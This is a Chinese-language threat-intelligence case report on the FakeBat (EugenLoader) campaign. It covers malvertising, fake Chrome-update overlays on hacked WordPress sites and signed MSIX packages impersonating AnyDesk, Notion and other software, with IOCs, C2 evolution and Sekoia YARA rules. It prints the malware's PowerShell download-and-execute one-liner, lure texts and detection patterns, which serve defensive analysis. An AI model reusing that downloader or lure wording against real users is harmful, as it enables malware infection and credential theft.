# [事件] FakeBat（EugenLoader）合法签名MSIX伪装AnyDesk投毒

* **攻击类型**：高危权限诱导 · 恶意广告品牌仿冒（Malvertising & Brand Impersonation）、合法签名 `.msix` / `.appx` 应用包投毒、被入侵站点假浏览器更新弹窗遮罩诱导（Fake Browser Update）与网页下载后 PowerShell 脚本执行
* **活跃时间与地区**：2022 年 12 月起作为 Loader-as-a-Service（MaaS）兜售，2023 年 9 月推出签名 MSIX 版本，2024 年上半叶大规模活跃（Sekoia 观测至 2024 年 6 月，7 月 25 日现身 Calendly 仿冒广告），短暂沉寂约 3 个月后于 2024 年 11 月 8 日经 Malwarebytes 披露高调复出 · 欧美及全球企业与个人用户（含 Web3 社区） · Sekoia 通过 PublicWWW 检出逾 250 个被注入恶意更新弹窗的站点、FOFA 检出逾 120 个，实际估算达数千个 WordPress 站点；累计追踪到逾 130 个高置信度 FakeBat C2 域名
* **涉事软件与样本**：
  * **威胁家族与运营者**：`FakeBat`（又名 `EugenLoader`、`PaykLoader`），由匿名运营者 `Eugenfest` / `Payk_34`（Telegram 支持账号 `spektr`）在 `Exploit` 与 `XSS` 等地下论坛以 MaaS 及按次安装分发（PPI）模式出售（MSI 版 \$1,000/周、\$2,500/月；MSIX 版 \$1,500/周、\$4,000/月；MSI+签名版 \$1,800/周、\$5,000/月；托管落地页分发服务 \$3,000 起）
  * **仿冒目标软件（共 26+ 款主流办公、开发、安全与远程控制软件）**：`AnyDesk`、`Notion`、`Zoom`、`KeePass`、`1Password`、`Advanced SystemCare`、`Bandicam`、`Blender`、`Braavos`、`Calendly`、`Cisco Webex`、`Epic Games`、`Google Chrome`、`Inkscape`、`Microsoft OneNote`、`Microsoft Teams`、`OBS Studio`、`OpenProject`、`Play WGT Golf`、`Python`、`Shapr3D`、`Todoist`、`Trading View`、`Trello`、`VMware`、`Webull`、`WinRAR`，以及高仿 `beoble` 的虚假 Web3 聊天软件 `GetMess`
  * **投递载荷与核心样本**：带有效代码签名证书的 Windows `.msix` / `.appx` 安装包（如 `AnyDesk-x86.msix` MD5 `4f2e138b6891395a408368a9a5998304`；`GoogleChrome-x86.msix` SHA-256 `c336d98d8d4810666ee4693e8c3a2a34191bad864d6b46e468a7eed36e7085f4`；`Getmess.msix` SHA-256 `12ea41f2dfa89ad86f082fdf80ca57f14cd8a8f27280aca4f18111758de96d15`；`Notion.appx` SHA-256 `34c46b358a139f1a472b0120a95b4f21d32be5c93bc2d1a5608efb557aa0b9de`）；内嵌恶意启动 PowerShell 脚本（如 `iiu.ps1`、`boci.ps1` SHA-256 `b5ed2f42359e809bf171183a444457c378355d07b414f5828e1e4f7b35bb505f`、`ynwje.ps1` SHA-256 `72a1f6e7979daae38d8e0e14893db4c182b8362acc5d721141ed328ed02c7e28`）；二阶段载荷 `1.jar`（PaykRunPE，SHA-256 `2de8a18814cd66704edec08ae4b37e466c9986540da94cd61b2ca512d495b91a`）、加密资源 `JwefqUQWCg`（SHA-256 `6341d1b4858830ad691344a7b88316c49445754a98e7fd4a39a190c590e8a4db`）与最终解密窃密木马 `LummaC2`（user ID `9zXsP2`，SHA-256 `de64c6a881be736aeecbf665709baa89e92acf48c34f9071b8a29a5e53802019`）及其他按需分发家族（`IcedID`、`RedLine`、`Rhadamanthys`、`SmokeLoader`、`SectopRAT`、`Ursnif`）
  * **恶意广告链、仿冒下载站与分发域名**：跟踪模板 `smart.link`、斗篷域名 `solomonegbe[.]com`、仿冒落地页 `amydlesk[.]com`、`notion[.]ramchhaya.com`、`notilon[.]co`、`notliion[.]com`、`notlon[.]top`、`notlilon[.]co`、`notion.findreaders[.]com`、`findreaders[.]com`、`notion.ilusofficial[.]com`、`app.getmess[.]io`、`getmess[.]download`、`brow-ser-update[.]top`、`photoshop-adobe[.]shop`、`monkeybeta[.]com`、`furnotilioin[.]site`、`furliumalerer[.]site`、`pastebin[.]pl/view/raw/a58044c5`
  * **典型 FakeBat C2 与基础设施**：`utr-jopass[.]com/buy/`、`utr-krubz[.]com/buy/`、`utd-gochisu[.]com`、`utd-corts[.]com/buy/`、`ghf-gopp1rip[.]com`、`clk-info[.]site`、`3010cars[.]top`（2023 年 12 月至 2024 年 3 月集群统一托管于 `62.204.41[.]98` / AS59425；2024 年 3 月至 6 月集群托管于 `185.198.59[.]26` 与 `194.36.191[.]196` / AS60117 Host Sailor Ltd）；LummaC2 C2 包括 `rottieud[.]sbs`、`relalingj[.]sbs`、`repostebhu[.]sbs`、`thinkyyokej[.]sbs`、`tamedgeesy[.]sbs`、`explainvees[.]sbs`、`brownieyuz[.]sbs`、`slippyhost[.]cfd`、`ducksringjk[.]sbs`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触与引流（恶意广告、被入侵站点注入与社交诱骗）

* **行为序列与强迫交互**：
  1. **渠道一·搜索引擎恶意广告（Google Ads + Tracking Template Cloaking）**：攻击者购买 Google Ads 推广位，在用户搜索 `AnyDesk`、`Notion`、`Zoom` 等办公软件时于搜索结果顶部展示外观完全逼真的赞助广告（附带官方品牌 Logo 与显示网址）。点击链接后利用点击跟踪模板（如 `smart.link`）与斗篷域名（如 `solomonegbe[.]com`）过滤安全爬虫与非目标访客——非目标访客被正常重定向至官网（如 `notion.so`），目标受害者则落入高仿钓鱼落地页（如 `amydlesk[.]com` 或 `notion[.]ramchhaya.com`）。
  2. **渠道二·被入侵 WordPress 站点强制遮罩弹窗**：攻击者在数以百计乃至数千个被入侵的 WordPress 网站中注入恶意 HTML 与 JavaScript，设置全局遮罩层锁死原网页交互，并在右上角弹出虚假 Chrome 浏览器漏洞更新提示。
  3. **渠道三·Web3 社交平台邀请码定向钓鱼**：2024 年 5 月 15 日起，攻击者利用被盗 X（Twitter）、Telegram 及 Discord 账号在 Web3 社群推广仿冒聊天应用 `beoble` 的虚假品牌 `GetMess`（`app.getmess[.]io`），配置高仿真官网、认证社媒档案与宣传视频，并强制要求输入「邀请码（Invitation code）」方可解锁下载链接，既提升可信度又屏蔽自动化安全爬虫。
  4. **黑产上游 MaaS 供应链支撑**：运营者 `Payk_34` 在 XSS 与 Exploit 论坛限定席位出租具备“绕过 Google 垃圾软件政策及默认绕过 Microsoft SmartScreen”的签名 MSIX 加载器及托管分发服务。
* **真实诱骗原话 / 界面文案**：

> **【被入侵 WordPress 网页虚假浏览器更新弹窗文案】**
> * `"Warning Exploit Chrome Detect"`（警告：检测到 Chrome 漏洞利用）
> * `"Update Chrome Browser"`（更新 Chrome 浏览器）
> * 按钮文案：`"Update"`（更新）
>
> **【高仿 AnyDesk 钓鱼官网界面文案】**
> * `"Better | Software"`
> * `"The smart choice for remote access"`（远程访问的明智之选）
> * `"Version 8 for Windows is Out Now"`（Windows 版第 8 版现已发布）
> * 按钮文案：`"Download Now"`（立即下载）
>
> **【地下论坛 MaaS 广告原话（Payk_34 于 2023 年 9 月 2 日发布于 XSS 论坛）】**
> * `"Сдается две версии лодера ... MSIX: Обход гугл алерта по дефолту; Защита от VirusTotal; Подстраивается под официальный софт ... Обход Microsoft SmartScreen по дефолту; Файл подписан валидным сертификатом"`（提供两个版本加载器……MSIX 版：默认绕过 Google 警报；防 VirusTotal 查杀；伪装成官方软件……默认绕过 Microsoft SmartScreen；文件使用有效证书签名）

![阶段 1 实景（报告原图）：Payk_34 在 XSS 论坛发布的 FakeBat MaaS 招租帖，重点兜售默认绕过 SmartScreen 的有效证书签名 MSIX 构建版本](../../assets/report_screenshots/p1_perm/www-sekoia-com-a294bae67a_5120374f.png)

#### 阶段 2：诱导进入与下载（跳转 `/download/dwnl.php` 投递签名 MSIX/APPX）

* **行为序列与强迫交互**：
  1. **网页交互遮罩劫持与统一跳转端点**：用户在仿冒 AnyDesk 站点（`hxxps://amydlesk[.]com/`）点击 `"Download Now"`，或在被黑宠物护理站（如 `My Puppy`）中因 `aria-hidden="true"` 遮罩无法操作原页面而被迫点击悬浮窗的 `"Update"` 按钮。
  2. **跨站重定位下载签名应用包**：网页脚本统一重定向至各分发站点下的 `/download/dwnl.php` 接口（如 `hxxps://amydlesk[.]com/download/dwnl.php`、`hxxps://brow-ser-update[.]top/download/dwnl.php` 或 `hxxps://app.getmess[.]io/download/dwnl.php`），随即从关联载荷托管域名拉取已签署有效代码签名证书的 Windows `.msix` 或 `.appx` 安装包（如 `hxxps://monkeybeta[.]com/build/AnyDesk-x86.msix`、`hxxps://brow-ser-update[.]top/GoogleChrome-x86.msix`、`hxxps://getmess[.]download/Getmess.msix`、`furnotilioin[.]site/Notion[.]appx`）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段额外文字话术（延续阶段 1 网页下载引导界面）。

![阶段 2 实景（报告原图）：仿冒 AnyDesk 官网域名 amydlesk[.]com 界面，点击 Download Now 经 ./download/dwnl.php 下载签名恶意文件 AnyDesk-x86.msix](../../assets/report_screenshots/p1_perm/www-sekoia-com-a294bae67a_dbb73cbf.png)

![阶段 2 实景（报告原图）：被注入恶意代码并设置全页遮罩的 WordPress 宠物站点，右上角弹出虚假 Chrome 漏洞更新框并跳转下载 GoogleChrome-x86.msix](../../assets/report_screenshots/p1_perm/www-sekoia-com-a294bae67a_51db7322.png)

#### 阶段 3：端内强迫交互与权限授权 / 安装触发

* **行为序列与强迫交互**：
  1. **利用合法签名与 MSIX 封装规避系统告警**：受害者双击下载的 `AnyDesk-x86.msix` 或 `Notion.appx`，由于安装包携带购买或窃取的有效数字签名证书，Windows SmartScreen 信任校验与部分终端安全软件警报被显著压低或直接放行。
  2. **Windows 应用安装程序诱导点击安装并触发启动脚本**：系统拉起常规 Windows App Installer 安装界面展示伪装的软件名称与图标，用户点击确认安装后，MSIX 包内的初始恶意 PowerShell 脚本（如 `iiu.ps1`、`boci.ps1`、`ynwje.ps1`）随安装动作自动触发执行。
* **真实诱骗原话 / 界面文案**：原文未披露 Windows App Installer 弹窗的逐字截图文本。

#### 阶段 4：窃密、加载与收割

* **行为序列与强迫交互**：
  1. **一阶段 PowerShell 校验并拉取二阶段脚本**：初始 PowerShell 脚本携带特定 `UserAgent`（如 `lkmns32Sf3lkn`）访问 FakeBat C2 接口（早期为 `/?status=start&av=...`，2023 年底至 2024 年 3 月改为 `/check.php`，2024 年 3 月至 6 月改为 `/profile/`、`/profile1/` 与 `/buy/`，2024 年 11 月复出样本连接 `ghf-gopp1rip[.]com`），C2 根据 `User-Agent`、IP 与地理位置过滤目标后返回二阶段指令；在早期变体中还会通过 WMI 采集主机操作系统、`Win32_ComputerSystem`、域环境及 `AntiVirusProduct` 等指纹信息上报。
  2. **AMSI 绕过与内存进程镂空注入**：在 2024 年 11 月复出案例中，二阶段 PowerShell 在沙箱指纹校验后加载经典 RastaMouse AMSI 绕过脚本，拉取并运行经 `.NET Reactor` 混淆的载荷 `1.jar`（PaykRunPE，托管于 `furliumalerer[.]site/1.jar` 等路径），使用 AES 解密内嵌资源 `JwefqUQWCg`，再通过进程镂空（Process Hollowing）注入合法系统进程 `MSBuild.exe`。
  3. **多家族商业窃密/远控载荷变现**：注入完成后落地最终载荷 `LummaC2` 窃密木马（用户 ID `9zXsP2`）及其他客户购买投放的 `IcedID`、`RedLine`、`Rhadamanthys`、`SmokeLoader`、`SectopRAT` 或 `Ursnif`，批量窃取浏览器凭据、Web3 加密钱包、NFT 资产密钥与企业内网初始访问权限（部分攻击进一步移交至 `BlackCat`、`Royal` 等勒索软件团伙）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段面向受害者的提示文本（全程后台静默执行）。

---


![阶段 1 实景（报告原图）：Google 搜索 slack 顶部出现的恶意赞助商广告截图](../../assets/report_screenshots/p1_perm/www-malwarebytes-com-e687596944_21996ead.png)

![阶段 1 实景（报告原图）：Google My Ad Center 披露该广告由香港注册账号 CVC International Limited 投放](../../assets/report_screenshots/p1_perm/www-malwarebytes-com-e687596944_61b9af43.png)

![阶段 1 实景（报告原图）：Google 广告透明中心显示被劫持账号平时投放亚洲消费品广告并夹杂 Slack 恶意广告](../../assets/report_screenshots/p1_perm/www-malwarebytes-com-e687596944_f5b1b602.png)

### 真实样本静态逆向与代码对抗特征

* **被入侵 WordPress 网页注入遮罩与假更新结构（Sekoia 公开分析）**：
  * 利用 HTML 类名 `"hustle-popup-mask hustle-optin-mask"` 并设置 `aria-hidden="true"` 遮蔽原始网页内容，阻断用户正常交互以强制聚焦假更新提示；
  * 在 `"hustle-group-content"` 类中引入 jQuery 并留有俄语注释 `"Подключение jQuery"`（意为连接 jQuery）；
  * 通过类 `"ad"` 在页面右上角定位浮动容器，在 `"top"` 与 `"content"` 类中渲染 `"Warning Exploit Chrome Detect"`、Chrome 图标与 `"Update Chrome Browser"`，点击 `"bottom"` 类按钮触发跳转至 `/download/dwnl.php`。
* **MSIX 内嵌一阶段 PowerShell 下载执行器（2024 年 6 月典型模板）**：
  ```powershell
  &{$zqpl='hxxps://utr-krubz[.]com/buy/';$zqplii='lkmns32Sf3lkn';$iiii=(iwr -Uri $zqpl -UserAgent $zqplii -UseBasicParsing).Content; iex $iiii}
  ```
* **C2 流量过滤与指纹上报参数演化**：
  * **2023 年 8 月 – 12 月**：向 C2 根路径 `/` 提交 `av`、`domain`、`key`、`site`、`status`、`os` 查询参数（如 `hxxps://3010cars[.]top/?status=start&av=Names&domain=$domain&os=$urlEncodedOsCaption`），后续下载伪装成 `.jpg` 或 `.targ.gpg` 的加密载荷并用 `tar`/`gpg` 参数解密解包；
  * **2023 年 12 月 – 2024 年 3 月**：改用高度混淆的 PowerShell 模板并取消主机指纹采集，请求 `/check.php` 端点，若被 C2 过滤规则拦截则返回 `Server: nginx/1.18.0 (Ubuntu)` 与 `Content-Length: 0`；
  * **2024 年 3 月 – 6 月**：切换为 `/profile/`、`/profile1/` 及 `/buy/` 端点，被过滤请求返回 `Server: LiteSpeed`（503 状态码且无 `cache-control` 响应头，Payload 长度 0）。
* **Sekoia 公开 YARA 检测规则（初始下载器与指纹采集器）**：
  ```yara
  rule loader_fakebat_initial_powershell_may24 {
      meta:
          malware = "FakeBat"
          description = "Finds FakeBat initial PowerShell script downloading and executing the next-stage payload."
          source = "Sekoia.io"
          classification = "TLP:WHITE"
      strings:
          $str01 = "='http" wide
          $str02 = "=(iwr -Uri $" wide
          $str03 = " -UserAgent $" wide
          $str04 = " -UseBasicParsing).Content; iex $" wide
      condition:
          3 of ($str*) and filesize < 1KB
  }

  rule loader_fakebat_powershell_fingerprint_may24 {
      meta:
          malware = "FakeBat"
          description = "Finds FakeBat PowerShell script fingerprinting the infected host."
          source = "Sekoia.io"
          classification = "TLP:WHITE"
      strings:
          $str01 = "Get-WmiObject Win32_ComputerSystem" ascii
          $str02 = "-Class AntiVirusProduct" ascii
          $str03 = "status = \"start\"" ascii
          $str04 = " | ConvertTo-Json" ascii
          $str05 = ".FromXmlString(" ascii
          $str06 = " = Invoke-RestMethod -Uri " ascii
          $str07 = ".Exception.Response.StatusCode -eq 'ServiceUnavailable'" ascii
          $str08 = "Invoke-WebRequest -Uri $url -OutFile " ascii
          $str09 = "--batch --yes --passphrase-fd" ascii
          $str10 = "--decrypt --output" ascii
          $str11 = "Invoke-Expression \"tar --extract --file=" ascii
      condition:
          7 of ($str*) and filesize < 10KB
  }
  ```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Exposing FakeBat loader distribution methods and adversary infrastructure - Sekoia](https://www.sekoia.com/blog/exposing-fakebat-loader-distribution-methods-and-adversary-infrastructure)
  * [Hello again, FakeBat: popular loader returns after months-long hiatus - Malwarebytes](https://www.malwarebytes.com/blog/threat-intel/2024/11/hello-again-fakebat-popular-loader-returns-after-months-long-hiatus)
* 同案合并归档补充哈希（源自合并前同实例条目 `[事件] Google搜索恶意广告仿冒AnyDesk TeamViewer与Zoom投递FakeBat加载器.md`）：`1bb51d62457f606e947a4e7ce86198e9956ae1fe4e51e4e945370cc25fe6bfff`、`400277618bd2591efb2eb22ac0041c1c5561d96c479a60924ef799de3e2d290c`、`59e5e07ffa53ad721bc6b4c2ef435e08ae5b1286cda51415303978da474032d2`、`7265ffdbe31dd96d6e6c8ead5a56817c905ff012418546e2233b7dce22372630`、`9aa39f017b50dcc2214ce472d3967721c676a7826030c2e34cb95c495dba4960`
* [Malwarebytes: Fraudulent Search Ads & Malvertisers](https://www.malwarebytes.com/blog/threat-intel/2024/08/fraudulent-slack-ad-shows-malvertisers-patience-and-skills)
